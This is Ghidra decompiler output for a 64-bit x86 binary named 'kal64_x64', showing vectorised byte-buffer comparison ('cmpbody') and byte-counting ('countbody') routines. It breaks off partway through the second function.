/*
 * Decompilato con Ghidra 11.4.3
 * Programma: kal64_x64
 * Architettura: x86:LE:64:default
 * Filtro funzioni: .*
 */

// ---- cmpbody @ 00402f20 ----

long cmpbody(undefined1 (*param_1) [32],undefined1 (*param_2) [32],ulong param_3)

{
  long lVar1;
  undefined1 auVar2 [32];
  uint uVar3;
  ulong uVar4;
  byte bVar5;
  ulong uVar6;
  ulong unaff_RBX;
  ulong uVar7;
  undefined1 auVar8 [16];
  undefined1 auVar9 [16];
  undefined1 auVar10 [16];
  undefined1 auVar11 [16];
  undefined1 auVar12 [16];
  
  if (param_2 != param_1) {
    uVar7 = param_3;
    if ((long)unaff_RBX < (long)param_3) {
      uVar7 = unaff_RBX;
    }
    if (uVar7 < 8) {
      if (uVar7 * -8 != 0) {
        bVar5 = (byte)(uVar7 * -8);
        if ((byte)param_2 < 0xf9) {
          uVar4 = *(ulong *)*param_2;
        }
        else {
          uVar4 = *(ulong *)(param_2[-1] + uVar7 + 0x18) >> (bVar5 & 0x3f);
        }
        uVar4 = uVar4 << (bVar5 & 0x3f);
        if ((byte)param_1 < 0xf9) {
          uVar7 = *(ulong *)*param_1;
        }
        else {
          uVar7 = *(ulong *)(param_1[-1] + uVar7 + 0x18) >> (bVar5 & 0x3f);
        }
        uVar7 = uVar7 << (bVar5 & 0x3f);
        uVar4 = uVar4 >> 0x38 | (uVar4 & 0xff000000000000) >> 0x28 |
                (uVar4 & 0xff0000000000) >> 0x18 | (uVar4 & 0xff00000000) >> 8 |
                (uVar4 & 0xff000000) << 8 | (uVar4 & 0xff0000) << 0x18 | (uVar4 & 0xff00) << 0x28 |
                uVar4 << 0x38;
        uVar7 = (uVar7 >> 0x38 | (uVar7 & 0xff000000000000) >> 0x28 |
                 (uVar7 & 0xff0000000000) >> 0x18 | (uVar7 & 0xff00000000) >> 8 |
                 (uVar7 & 0xff000000) << 8 | (uVar7 & 0xff0000) << 0x18 | (uVar7 & 0xff00) << 0x28 |
                uVar7 << 0x38) ^ uVar4;
        if (uVar7 != 0) {
          lVar1 = 0x3f;
          if (uVar7 != 0) {
            for (; uVar7 >> lVar1 == 0; lVar1 = lVar1 + -1) {
            }
          }
          return (uVar4 >> ((byte)lVar1 & 0x3f) & 1) * 2 + -1;
        }
      }
      goto LAB_0040304b;
    }
    if (0x3f < uVar7) {
      if (DAT_0071fca4 == '\x01') {
        do {
          auVar2 = vpcmpeqb_avx2(*param_1,*param_2);
          uVar3 = ((uint)(SUB321(auVar2 >> 7,0) & 1) | (uint)(SUB321(auVar2 >> 0xf,0) & 1) << 1 |
                   (uint)(SUB321(auVar2 >> 0x17,0) & 1) << 2 |
                   (uint)(SUB321(auVar2 >> 0x1f,0) & 1) << 3 |
                   (uint)(SUB321(auVar2 >> 0x27,0) & 1) << 4 |
                   (uint)(SUB321(auVar2 >> 0x2f,0) & 1) << 5 |
                   (uint)(SUB321(auVar2 >> 0x37,0) & 1) << 6 |
                   (uint)(SUB321(auVar2 >> 0x3f,0) & 1) << 7 |
                   (uint)(SUB321(auVar2 >> 0x47,0) & 1) << 8 |
                   (uint)(SUB321(auVar2 >> 0x4f,0) & 1) << 9 |
                   (uint)(SUB321(auVar2 >> 0x57,0) & 1) << 10 |
                   (uint)(SUB321(auVar2 >> 0x5f,0) & 1) << 0xb |
                   (uint)(SUB321(auVar2 >> 0x67,0) & 1) << 0xc |
                   (uint)(SUB321(auVar2 >> 0x6f,0) & 1) << 0xd |
                   (uint)(SUB321(auVar2 >> 0x77,0) & 1) << 0xe |
                   (uint)SUB321(auVar2 >> 0x7f,0) << 0xf |
                   (uint)(SUB321(auVar2 >> 0x87,0) & 1) << 0x10 |
                   (uint)(SUB321(auVar2 >> 0x8f,0) & 1) << 0x11 |
                   (uint)(SUB321(auVar2 >> 0x97,0) & 1) << 0x12 |
                   (uint)(SUB321(auVar2 >> 0x9f,0) & 1) << 0x13 |
                   (uint)(SUB321(auVar2 >> 0xa7,0) & 1) << 0x14 |
                   (uint)(SUB321(auVar2 >> 0xaf,0) & 1) << 0x15 |
                   (uint)(SUB321(auVar2 >> 0xb7,0) & 1) << 0x16 |
                   (uint)SUB321(auVar2 >> 0xbf,0) << 0x17 |
                   (uint)(SUB321(auVar2 >> 199,0) & 1) << 0x18 |
                   (uint)(SUB321(auVar2 >> 0xcf,0) & 1) << 0x19 |
                   (uint)(SUB321(auVar2 >> 0xd7,0) & 1) << 0x1a |
                   (uint)(SUB321(auVar2 >> 0xdf,0) & 1) << 0x1b |
                   (uint)(SUB321(auVar2 >> 0xe7,0) & 1) << 0x1c |
                   (uint)(SUB321(auVar2 >> 0xef,0) & 1) << 0x1d |
                   (uint)(SUB321(auVar2 >> 0xf7,0) & 1) << 0x1e |
                  (uint)(byte)(auVar2[0x1f] >> 7) << 0x1f) ^ 0xffffffff;
          uVar4 = (ulong)uVar3;
          if (uVar3 != 0) goto LAB_00402f9d;
          auVar2 = vpcmpeqb_avx2(param_1[1],param_2[1]);
          uVar3 = ((uint)(SUB321(auVar2 >> 7,0) & 1) | (uint)(SUB321(auVar2 >> 0xf,0) & 1) << 1 |
                   (uint)(SUB321(auVar2 >> 0x17,0) & 1) << 2 |
                   (uint)(SUB321(auVar2 >> 0x1f,0) & 1) << 3 |
                   (uint)(SUB321(auVar2 >> 0x27,0) & 1) << 4 |
                   (uint)(SUB321(auVar2 >> 0x2f,0) & 1) << 5 |
                   (uint)(SUB321(auVar2 >> 0x37,0) & 1) << 6 |
                   (uint)(SUB321(auVar2 >> 0x3f,0) & 1) << 7 |
                   (uint)(SUB321(auVar2 >> 0x47,0) & 1) << 8 |
                   (uint)(SUB321(auVar2 >> 0x4f,0) & 1) << 9 |
                   (uint)(SUB321(auVar2 >> 0x57,0) & 1) << 10 |
                   (uint)(SUB321(auVar2 >> 0x5f,0) & 1) << 0xb |
                   (uint)(SUB321(auVar2 >> 0x67,0) & 1) << 0xc |
                   (uint)(SUB321(auVar2 >> 0x6f,0) & 1) << 0xd |
                   (uint)(SUB321(auVar2 >> 0x77,0) & 1) << 0xe |
                   (uint)SUB321(auVar2 >> 0x7f,0) << 0xf |
                   (uint)(SUB321(auVar2 >> 0x87,0) & 1) << 0x10 |
                   (uint)(SUB321(auVar2 >> 0x8f,0) & 1) << 0x11 |
                   (uint)(SUB321(auVar2 >> 0x97,0) & 1) << 0x12 |
                   (uint)(SUB321(auVar2 >> 0x9f,0) & 1) << 0x13 |
                   (uint)(SUB321(auVar2 >> 0xa7,0) & 1) << 0x14 |
                   (uint)(SUB321(auVar2 >> 0xaf,0) & 1) << 0x15 |
                   (uint)(SUB321(auVar2 >> 0xb7,0) & 1) << 0x16 |
                   (uint)SUB321(auVar2 >> 0xbf,0) << 0x17 |
                   (uint)(SUB321(auVar2 >> 199,0) & 1) << 0x18 |
                   (uint)(SUB321(auVar2 >> 0xcf,0) & 1) << 0x19 |
                   (uint)(SUB321(auVar2 >> 0xd7,0) & 1) << 0x1a |
                   (uint)(SUB321(auVar2 >> 0xdf,0) & 1) << 0x1b |
                   (uint)(SUB321(auVar2 >> 0xe7,0) & 1) << 0x1c |
                   (uint)(SUB321(auVar2 >> 0xef,0) & 1) << 0x1d |
                   (uint)(SUB321(auVar2 >> 0xf7,0) & 1) << 0x1e |
                  (uint)(byte)(auVar2[0x1f] >> 7) << 0x1f) ^ 0xffffffff;
          uVar4 = (ulong)uVar3;
          if (uVar3 != 0) goto LAB_00402f8b;
          param_2 = param_2 + 2;
          param_1 = param_1 + 2;
          uVar7 = uVar7 - 0x40;
        } while (0x3f < uVar7);
      }
      else {
        do {
          auVar9[0] = -((*param_1)[0] == (*param_2)[0]);
          auVar9[1] = -((*param_1)[1] == (*param_2)[1]);
          auVar9[2] = -((*param_1)[2] == (*param_2)[2]);
          auVar9[3] = -((*param_1)[3] == (*param_2)[3]);
          auVar9[4] = -((*param_1)[4] == (*param_2)[4]);
          auVar9[5] = -((*param_1)[5] == (*param_2)[5]);
          auVar9[6] = -((*param_1)[6] == (*param_2)[6]);
          auVar9[7] = -((*param_1)[7] == (*param_2)[7]);
          auVar9[8] = -((*param_1)[8] == (*param_2)[8]);
          auVar9[9] = -((*param_1)[9] == (*param_2)[9]);
          auVar9[10] = -((*param_1)[10] == (*param_2)[10]);
          auVar9[0xb] = -((*param_1)[0xb] == (*param_2)[0xb]);
          auVar9[0xc] = -((*param_1)[0xc] == (*param_2)[0xc]);
          auVar9[0xd] = -((*param_1)[0xd] == (*param_2)[0xd]);
          auVar9[0xe] = -((*param_1)[0xe] == (*param_2)[0xe]);
          auVar9[0xf] = -((*param_1)[0xf] == (*param_2)[0xf]);
          uVar4 = (ulong)(ushort)((ushort)(SUB161(auVar9 >> 7,0) & 1) |
                                  (ushort)(SUB161(auVar9 >> 0xf,0) & 1) << 1 |
                                  (ushort)(SUB161(auVar9 >> 0x17,0) & 1) << 2 |
                                  (ushort)(SUB161(auVar9 >> 0x1f,0) & 1) << 3 |
                                  (ushort)(SUB161(auVar9 >> 0x27,0) & 1) << 4 |
                                  (ushort)(SUB161(auVar9 >> 0x2f,0) & 1) << 5 |
                                  (ushort)(SUB161(auVar9 >> 0x37,0) & 1) << 6 |
                                  (ushort)(SUB161(auVar9 >> 0x3f,0) & 1) << 7 |
                                  (ushort)(SUB161(auVar9 >> 0x47,0) & 1) << 8 |
                                  (ushort)(SUB161(auVar9 >> 0x4f,0) & 1) << 9 |
                                  (ushort)(SUB161(auVar9 >> 0x57,0) & 1) << 10 |
                                  (ushort)(SUB161(auVar9 >> 0x5f,0) & 1) << 0xb |
                                  (ushort)(SUB161(auVar9 >> 0x67,0) & 1) << 0xc |
                                  (ushort)(SUB161(auVar9 >> 0x6f,0) & 1) << 0xd |
                                  (ushort)(SUB161(auVar9 >> 0x77,0) & 1) << 0xe |
                                 (ushort)(auVar9[0xf] >> 7) << 0xf) ^ 0xffff;
          if (uVar4 != 0) goto LAB_00402f9d;
          auVar10[0] = -((*param_1)[0x10] == (*param_2)[0x10]);
          auVar10[1] = -((*param_1)[0x11] == (*param_2)[0x11]);
          auVar10[2] = -((*param_1)[0x12] == (*param_2)[0x12]);
          auVar10[3] = -((*param_1)[0x13] == (*param_2)[0x13]);
          auVar10[4] = -((*param_1)[0x14] == (*param_2)[0x14]);
          auVar10[5] = -((*param_1)[0x15] == (*param_2)[0x15]);
          auVar10[6] = -((*param_1)[0x16] == (*param_2)[0x16]);
          auVar10[7] = -((*param_1)[0x17] == (*param_2)[0x17]);
          auVar10[8] = -((*param_1)[0x18] == (*param_2)[0x18]);
          auVar10[9] = -((*param_1)[0x19] == (*param_2)[0x19]);
          auVar10[10] = -((*param_1)[0x1a] == (*param_2)[0x1a]);
          auVar10[0xb] = -((*param_1)[0x1b] == (*param_2)[0x1b]);
          auVar10[0xc] = -((*param_1)[0x1c] == (*param_2)[0x1c]);
          auVar10[0xd] = -((*param_1)[0x1d] == (*param_2)[0x1d]);
          auVar10[0xe] = -((*param_1)[0x1e] == (*param_2)[0x1e]);
          auVar10[0xf] = -((*param_1)[0x1f] == (*param_2)[0x1f]);
          uVar4 = (ulong)(ushort)((ushort)(SUB161(auVar10 >> 7,0) & 1) |
                                  (ushort)(SUB161(auVar10 >> 0xf,0) & 1) << 1 |
                                  (ushort)(SUB161(auVar10 >> 0x17,0) & 1) << 2 |
                                  (ushort)(SUB161(auVar10 >> 0x1f,0) & 1) << 3 |
                                  (ushort)(SUB161(auVar10 >> 0x27,0) & 1) << 4 |
                                  (ushort)(SUB161(auVar10 >> 0x2f,0) & 1) << 5 |
                                  (ushort)(SUB161(auVar10 >> 0x37,0) & 1) << 6 |
                                  (ushort)(SUB161(auVar10 >> 0x3f,0) & 1) << 7 |
                                  (ushort)(SUB161(auVar10 >> 0x47,0) & 1) << 8 |
                                  (ushort)(SUB161(auVar10 >> 0x4f,0) & 1) << 9 |
                                  (ushort)(SUB161(auVar10 >> 0x57,0) & 1) << 10 |
                                  (ushort)(SUB161(auVar10 >> 0x5f,0) & 1) << 0xb |
                                  (ushort)(SUB161(auVar10 >> 0x67,0) & 1) << 0xc |
                                  (ushort)(SUB161(auVar10 >> 0x6f,0) & 1) << 0xd |
                                  (ushort)(SUB161(auVar10 >> 0x77,0) & 1) << 0xe |
                                 (ushort)(auVar10[0xf] >> 7) << 0xf) ^ 0xffff;
          if (uVar4 != 0) {
            param_2 = (undefined1 (*) [32])(*param_2 + 0x10);
            param_1 = (undefined1 (*) [32])(*param_1 + 0x10);
            goto LAB_00402f9d;
          }
          auVar11[0] = -(param_1[1][0] == param_2[1][0]);
          auVar11[1] = -(param_1[1][1] == param_2[1][1]);
          auVar11[2] = -(param_1[1][2] == param_2[1][2]);
          auVar11[3] = -(param_1[1][3] == param_2[1][3]);
          auVar11[4] = -(param_1[1][4] == param_2[1][4]);
          auVar11[5] = -(param_1[1][5] == param_2[1][5]);
          auVar11[6] = -(param_1[1][6] == param_2[1][6]);
          auVar11[7] = -(param_1[1][7] == param_2[1][7]);
          auVar11[8] = -(param_1[1][8] == param_2[1][8]);
          auVar11[9] = -(param_1[1][9] == param_2[1][9]);
          auVar11[10] = -(param_1[1][10] == param_2[1][10]);
          auVar11[0xb] = -(param_1[1][0xb] == param_2[1][0xb]);
          auVar11[0xc] = -(param_1[1][0xc] == param_2[1][0xc]);
          auVar11[0xd] = -(param_1[1][0xd] == param_2[1][0xd]);
          auVar11[0xe] = -(param_1[1][0xe] == param_2[1][0xe]);
          auVar11[0xf] = -(param_1[1][0xf] == param_2[1][0xf]);
          uVar4 = (ulong)(ushort)((ushort)(SUB161(auVar11 >> 7,0) & 1) |
                                  (ushort)(SUB161(auVar11 >> 0xf,0) & 1) << 1 |
                                  (ushort)(SUB161(auVar11 >> 0x17,0) & 1) << 2 |
                                  (ushort)(SUB161(auVar11 >> 0x1f,0) & 1) << 3 |
                                  (ushort)(SUB161(auVar11 >> 0x27,0) & 1) << 4 |
                                  (ushort)(SUB161(auVar11 >> 0x2f,0) & 1) << 5 |
                                  (ushort)(SUB161(auVar11 >> 0x37,0) & 1) << 6 |
                                  (ushort)(SUB161(auVar11 >> 0x3f,0) & 1) << 7 |
                                  (ushort)(SUB161(auVar11 >> 0x47,0) & 1) << 8 |
                                  (ushort)(SUB161(auVar11 >> 0x4f,0) & 1) << 9 |
                                  (ushort)(SUB161(auVar11 >> 0x57,0) & 1) << 10 |
                                  (ushort)(SUB161(auVar11 >> 0x5f,0) & 1) << 0xb |
                                  (ushort)(SUB161(auVar11 >> 0x67,0) & 1) << 0xc |
                                  (ushort)(SUB161(auVar11 >> 0x6f,0) & 1) << 0xd |
                                  (ushort)(SUB161(auVar11 >> 0x77,0) & 1) << 0xe |
                                 (ushort)(auVar11[0xf] >> 7) << 0xf) ^ 0xffff;
          if (uVar4 != 0) goto LAB_00402f8b;
          auVar9 = *(undefined1 (*) [16])(param_2[1] + 0x10);
          auVar12[0] = -(param_1[1][0x10] == auVar9[0]);
          auVar12[1] = -(param_1[1][0x11] == auVar9[1]);
          auVar12[2] = -(param_1[1][0x12] == auVar9[2]);
          auVar12[3] = -(param_1[1][0x13] == auVar9[3]);
          auVar12[4] = -(param_1[1][0x14] == auVar9[4]);
          auVar12[5] = -(param_1[1][0x15] == auVar9[5]);
          auVar12[6] = -(param_1[1][0x16] == auVar9[6]);
          auVar12[7] = -(param_1[1][0x17] == auVar9[7]);
          auVar12[8] = -(param_1[1][0x18] == auVar9[8]);
          auVar12[9] = -(param_1[1][0x19] == auVar9[9]);
          auVar12[10] = -(param_1[1][0x1a] == auVar9[10]);
          auVar12[0xb] = -(param_1[1][0x1b] == auVar9[0xb]);
          auVar12[0xc] = -(param_1[1][0x1c] == auVar9[0xc]);
          auVar12[0xd] = -(param_1[1][0x1d] == auVar9[0xd]);
          auVar12[0xe] = -(param_1[1][0x1e] == auVar9[0xe]);
          auVar12[0xf] = -(param_1[1][0x1f] == auVar9[0xf]);
          uVar4 = (ulong)(ushort)((ushort)(SUB161(auVar12 >> 7,0) & 1) |
                                  (ushort)(SUB161(auVar12 >> 0xf,0) & 1) << 1 |
                                  (ushort)(SUB161(auVar12 >> 0x17,0) & 1) << 2 |
                                  (ushort)(SUB161(auVar12 >> 0x1f,0) & 1) << 3 |
                                  (ushort)(SUB161(auVar12 >> 0x27,0) & 1) << 4 |
                                  (ushort)(SUB161(auVar12 >> 0x2f,0) & 1) << 5 |
                                  (ushort)(SUB161(auVar12 >> 0x37,0) & 1) << 6 |
                                  (ushort)(SUB161(auVar12 >> 0x3f,0) & 1) << 7 |
                                  (ushort)(SUB161(auVar12 >> 0x47,0) & 1) << 8 |
                                  (ushort)(SUB161(auVar12 >> 0x4f,0) & 1) << 9 |
                                  (ushort)(SUB161(auVar12 >> 0x57,0) & 1) << 10 |
                                  (ushort)(SUB161(auVar12 >> 0x5f,0) & 1) << 0xb |
                                  (ushort)(SUB161(auVar12 >> 0x67,0) & 1) << 0xc |
                                  (ushort)(SUB161(auVar12 >> 0x6f,0) & 1) << 0xd |
                                  (ushort)(SUB161(auVar12 >> 0x77,0) & 1) << 0xe |
                                 (ushort)(auVar12[0xf] >> 7) << 0xf) ^ 0xffff;
          if (uVar4 != 0) {
            param_2 = (undefined1 (*) [32])(param_2[1] + 0x10);
            param_1 = (undefined1 (*) [32])(param_1[1] + 0x10);
            goto LAB_00402f9d;
          }
          param_2 = param_2 + 2;
          param_1 = param_1 + 2;
          uVar7 = uVar7 - 0x40;
        } while (0x40 < uVar7);
      }
    }
    for (; 0x10 < uVar7; uVar7 = uVar7 - 0x10) {
      auVar9 = *(undefined1 (*) [16])*param_2;
      auVar8[0] = -((*param_1)[0] == auVar9[0]);
      auVar8[1] = -((*param_1)[1] == auVar9[1]);
      auVar8[2] = -((*param_1)[2] == auVar9[2]);
      auVar8[3] = -((*param_1)[3] == auVar9[3]);
      auVar8[4] = -((*param_1)[4] == auVar9[4]);
      auVar8[5] = -((*param_1)[5] == auVar9[5]);
      auVar8[6] = -((*param_1)[6] == auVar9[6]);
      auVar8[7] = -((*param_1)[7] == auVar9[7]);
      auVar8[8] = -((*param_1)[8] == auVar9[8]);
      auVar8[9] = -((*param_1)[9] == auVar9[9]);
      auVar8[10] = -((*param_1)[10] == auVar9[10]);
      auVar8[0xb] = -((*param_1)[0xb] == auVar9[0xb]);
      auVar8[0xc] = -((*param_1)[0xc] == auVar9[0xc]);
      auVar8[0xd] = -((*param_1)[0xd] == auVar9[0xd]);
      auVar8[0xe] = -((*param_1)[0xe] == auVar9[0xe]);
      auVar8[0xf] = -((*param_1)[0xf] == auVar9[0xf]);
      uVar4 = (ulong)(ushort)((ushort)(SUB161(auVar8 >> 7,0) & 1) |
                              (ushort)(SUB161(auVar8 >> 0xf,0) & 1) << 1 |
                              (ushort)(SUB161(auVar8 >> 0x17,0) & 1) << 2 |
                              (ushort)(SUB161(auVar8 >> 0x1f,0) & 1) << 3 |
                              (ushort)(SUB161(auVar8 >> 0x27,0) & 1) << 4 |
                              (ushort)(SUB161(auVar8 >> 0x2f,0) & 1) << 5 |
                              (ushort)(SUB161(auVar8 >> 0x37,0) & 1) << 6 |
                              (ushort)(SUB161(auVar8 >> 0x3f,0) & 1) << 7 |
                              (ushort)(SUB161(auVar8 >> 0x47,0) & 1) << 8 |
                              (ushort)(SUB161(auVar8 >> 0x4f,0) & 1) << 9 |
                              (ushort)(SUB161(auVar8 >> 0x57,0) & 1) << 10 |
                              (ushort)(SUB161(auVar8 >> 0x5f,0) & 1) << 0xb |
                              (ushort)(SUB161(auVar8 >> 0x67,0) & 1) << 0xc |
                              (ushort)(SUB161(auVar8 >> 0x6f,0) & 1) << 0xd |
                              (ushort)(SUB161(auVar8 >> 0x77,0) & 1) << 0xe |
                             (ushort)(auVar8[0xf] >> 7) << 0xf) ^ 0xffff;
      if (uVar4 != 0) goto LAB_00402f9d;
      param_2 = (undefined1 (*) [32])(*param_2 + 0x10);
      param_1 = (undefined1 (*) [32])(*param_1 + 0x10);
    }
    if (8 < uVar7) {
      uVar4 = *(ulong *)*param_2;
      uVar6 = *(ulong *)*param_1;
      if (uVar4 != uVar6) goto LAB_00402fd6;
    }
    uVar4 = *(ulong *)(param_2[-1] + uVar7 + 0x18);
    uVar6 = *(ulong *)(param_1[-1] + uVar7 + 0x18);
    if (uVar4 != uVar6) {
LAB_00402fd6:
      uVar7 = uVar4 >> 0x38 | (uVar4 & 0xff000000000000) >> 0x28 | (uVar4 & 0xff0000000000) >> 0x18
              | (uVar4 & 0xff00000000) >> 8 | (uVar4 & 0xff000000) << 8 | (uVar4 & 0xff0000) << 0x18
              | (uVar4 & 0xff00) << 0x28 | uVar4 << 0x38;
      uVar4 = (uVar6 >> 0x38 | (uVar6 & 0xff000000000000) >> 0x28 | (uVar6 & 0xff0000000000) >> 0x18
               | (uVar6 & 0xff00000000) >> 8 | (uVar6 & 0xff000000) << 8 |
               (uVar6 & 0xff0000) << 0x18 | (uVar6 & 0xff00) << 0x28 | uVar6 << 0x38) ^ uVar7;
      lVar1 = 0x3f;
      if (uVar4 != 0) {
        for (; uVar4 >> lVar1 == 0; lVar1 = lVar1 + -1) {
        }
      }
      return (uVar7 >> ((byte)lVar1 & 0x3f) & 1) * 2 + -1;
    }
  }
LAB_0040304b:
  return ((ulong)(unaff_RBX == param_3) - 1) +
         (ulong)(unaff_RBX != param_3 && (long)param_3 <= (long)unaff_RBX) * 2;
LAB_00402f8b:
  param_2 = param_2 + 1;
  param_1 = param_1 + 1;
LAB_00402f9d:
  lVar1 = 0;
  if (uVar4 != 0) {
    for (; (uVar4 >> lVar1 & 1) == 0; lVar1 = lVar1 + 1) {
    }
  }
  return (ulong)((byte)(*param_1)[lVar1] < (byte)(*param_2)[lVar1]) * 2 + -1;
}

// ---- countbody @ 004031a0 ----

void countbody(undefined8 param_1,undefined1 (*param_2) [32],undefined8 param_3,
                 undefined8 param_4,ulong *param_5)

{
  undefined1 (*pauVar1) [32];
  char *pcVar2;
  undefined1 auVar3 [32];
  undefined1 auVar4 [32];
  undefined1 *puVar5;
  char in_AL;
  byte bVar6;
  ulong unaff_RBX;
  ulong uVar7;
  undefined1 auVar8 [16];
  undefined1 auVar9 [16];
  undefined1 auVar10 [16];
  undefined1 auVar11 [16];
  undefined1 auVar12 [32];
  
  bVar6 = (byte)unaff_RBX;
  if ((long)unaff_RBX < 0x10) {
    if (unaff_RBX == 0) {
      *param_5 = 0;
      return;
    }
    if (((ulong)(*param_2 + 0x10) & 0xff0) != 0) {
      auVar10[0] = -((*param_2)[0] == in_AL);
      auVar10[1] = -((*param_2)[1] == in_AL);
      auVar10[2] = -((*param_2)[2] == in_AL);
      auVar10[3] = -((*param_2)[3] == in_AL);
      auVar10[4] = -((*param_2)[4] == in_AL);
      auVar10[5] = -((*param_2)[5] == in_AL);
      auVar10[6] = -((*param_2)[6] == in_AL);
      auVar10[7] = -((*param_2)[7] == in_AL);
      auVar10[8] = -((*param_2)[8] == in_AL);
      auVar10[9] = -((*param_2)[9] == in_AL);
      auVar10[10] = -((*param_2)[10] == in_AL);
      auVar10[0xb] = -((*param_2)[0xb] == in_AL);
      auVar10[0xc] = -((*param_2)[0xc] == in_AL);
      auVar10[0xd] = -((*param_2)[0xd] == in_AL);
      auVar10[0xe] = -((*param_2)[0xe] == in_AL);
      auVar10[0xf] = -((*param_2)[0xf] == in_AL);
      *param_5 = (ulong)(uint)POPCOUNT((uint)(ushort)((ushort)(SUB161(auVar10 >> 7,0) & 1) |
                                                      (ushort)(SUB161(auVar10 >> 0xf,0) & 1) << 1 |
                                                      (ushort)(SUB161(auVar10 >> 0x17,0) & 1) << 2 |
                                                      (ushort)(SUB161(auVar10 >> 0x1f,0) & 1) << 3 |
                                                      (ushort)(SUB161(auVar10 >> 0x27,0) & 1) << 4 |
                                                      (ushort)(SUB161(auVar10 >> 0x2f,0) & 1) << 5 |
                                                      (ushort)(SUB161(auVar10 >> 0x37,0) & 1) << 6 |
                                                      (ushort)(SUB161(auVar10 >> 0x3f,0) & 1) << 7 |
                                                      (ushort)(SUB161(auVar10 >> 0x47,0) & 1) << 8 |
                                                      (ushort)(SUB161(auVar10 >> 0x4f,0) & 1) << 9 |
                                                      (ushort)(SUB161(auVar10 >> 0x57,0) & 1) << 10
                                                      | (ushort)(SUB161(auVar10 >> 0x5f,0) & 1) <<
                                                        0xb | (ushort)(SUB161(auVar10 >> 0x67,0) & 1
                                                                      ) << 0xc |
                                                      (ushort)(SUB161(auVar10 >> 0x6f,0) & 1) << 0xd
                                                      | (ushort)(SUB161(auVar10 >> 0x77,0) & 1) <<
                                                        0xe | (ushort)(auVar10[0xf] >> 7) << 0xf) &
                                       (int)(1L << (bVar6 & 0x3f)) - 1U);
      return;
    }
    pcVar2 = param_2[-1] + unaff_RBX + 0x10;
    auVar11[0] = -(*pcVar2 == in_AL);
    auVar11[1] = -(pcVar2[1] == in_AL);
    auVar11[2] = -(pcVar2[2] == in_AL);
    auVar11[3] = -(pcVar2[3] == in_AL);
    auVar11[4] = -(pcVar2[4] == in_AL);
    auVar11[5] = -(pcVar2[5] == in_AL);
    auVar11[6] = -(pcVar2[6] == in_AL);
    auVar11[7] = -(pcVar2[7] == in_AL);
    auVar11[8] = -(pcVar2[8] == in_AL);
    auVar11[9] = -(pcVar2[9] == in_AL);
    auVar11[10] = -(pcVar2[10] == in_AL);
    auVar11[0xb] = -(pcVar2[0xb] == in_AL);
    auVar11[0xc] = -(pcVar2[0xc] == in_AL);
    auVar11[0xd] = -(pcVar2[0xd] == in_AL);
    auVar11[0xe] = -(pcVar2[0xe] == in_AL);
    auVar11[0xf] = -(pcVar2[0xf] == in_AL);
    *param_5 = (ulong)(uint)POPCOUNT((uint)(ushort)((ushort)(SUB161(auVar11 >> 7,0) & 1) |
                                                    (ushort)(SUB161(auVar11 >> 0xf,0) & 1) << 1 |
                                                    (ushort)(SUB161(auVar11 >> 0x17,0) & 1) << 2 |
                                                    (ushort)(SUB161(auVar11 >> 0x1f,0) & 1) << 3 |
                                                    (ushort)(SUB161(auVar11 >> 0x27,0) & 1) << 4 |
                                                    (ushort)(SUB161(auVar11 >> 0x2f,0) & 1) << 5 |
                                                    (ushort)(SUB161(auVar11 >> 0x37,0) & 1) << 6 |
                                                    (ushort)(SUB161(auVar11 >> 0x3f,0) & 1) << 7 |
                                                    (ushort)(SUB161(auVar11 >> 0x47,0) & 1) << 8 |
                                                    (ushort)(SUB161(auVar11 >> 0x4f,0) & 1) << 9 |
                                                    (ushort)(SUB161(auVar11 >> 0x57,0) & 1) << 10 |
                                                    (ushort)(SUB161(auVar11 >> 0x5f,0) & 1) << 0xb |
                                                    (ushort)(SUB161(auVar11 >> 0x67,0) & 1) << 0xc |
                                                    (ushort)(SUB161(auVar11 >> 0x6f,0) & 1) << 0xd |
                                                    (ushort)(SUB161(auVar11 >> 0x77,0) & 1) << 0xe |
                                                   (ushort)(auVar11[0xf] >> 7) << 0xf) &
                                     (uint)((0xffffL >> (0x10 - bVar6 & 0x3f)) <<
                                           (0x10 - bVar6 & 0x3f)));
    return;
  }
  uVar7 = 0;
  if ((unaff_RBX < 0x40) || (DAT_0071fca4 != '\x01')) {
    pauVar1 = (undefined1 (*) [32])(param_2[-1] + unaff_RBX + 0x10);
    for (; param_2 <= pauVar1; param_2 = (undefined1 (*) [32])(*param_2 + 0x10)) {
      auVar8[0] = -((*param_2)[0] == in_AL);
      auVar8[1] = -((*param_2)[1] == in_AL);
      auVar8[2] = -((*param_2)[2] == in_AL);
      auVar8[3] = -((*param_2)[3] == in_AL);
      auVar8[4] = -((*param_2)[4] == in_AL);
      auVar8[5] = -((*param_2)[5] == in_AL);
      auVar8[6] = -((*param_2)[6] == in_AL);
      auVar8[7] = -((*param_2)[7] == in_AL);
      auVar8[8] = -((*param_2)[8] == in_AL);
      auVar8[9] = -((*param_2)[9] == in_AL);
      auVar8[10] = -((*param_2)[10] == in_AL);
      auVar8[0xb] = -((*param_2)[0xb] == in_AL);
      auVar8[0xc] = -((*param_2)[0xc] == in_AL);
      auVar8[0xd] = -((*param_2)[0xd] == in_AL);
      auVar8[0xe] = -((*param_2)[0xe] == in_AL);
      auVar8[0xf] = -((*param_2)[0xf] == in_AL);
      uVar7 = uVar7 + (uint)POPCOUNT((uint)(ushort)((ushort)(SUB161(auVar8 >> 7,0) & 1) |
                                                    (ushort)(SUB161(auVar8 >> 0xf,0) & 1) << 1 |
                                                    (ushort)(SUB161(auVar8 >> 0x17,0) & 1) << 2 |
                                                    (ushort)(SUB161(auVar8 >> 0x1f,0) & 1) << 3 |
                                                    (ushort)(SUB161(auVar8 >> 0x27,0) & 1) << 4 |
                                                    (ushort)(SUB161(auVar8 >> 0x2f,0) & 1) << 5 |
                                                    (ushort)(SUB161(auVar8 >> 0x37,0) & 1) << 6 |
                                                    (ushort)(SUB161(auVar8 >> 0x3f,0) & 1) << 7 |
                                                    (ushort)(SUB161(auVar8 >> 0x47,0) & 1) << 8 |
                                                    (ushort)(SUB161(auVar8 >> 0x4f,0) & 1) << 9 |
                                                    (ushort)(SUB161(auVar8 >> 0x57,0) & 1) << 10 |
                                                    (ushort)(SUB161(auVar8 >> 0x5f,0) & 1) << 0xb |
                                                    (ushort)(SUB161(auVar8 >> 0x67,0) & 1) << 0xc |
                                                    (ushort)(SUB161(auVar8 >> 0x6f,0) & 1) << 0xd |
                                                    (ushort)(SUB161(auVar8 >> 0x77,0) & 1) << 0xe |
                                                   (ushort)(auVar8[0xf] >> 7) << 0xf));
    }
    if ((unaff_RBX & 0xf) != 0) {
      bVar6 = 0x10 - (char)(unaff_RBX & 0xf);
      auVar9[0] = -((*pauVar1)[0] == in_AL);
      auVar9[1] = -((*pauVar1)[1] == in_AL);
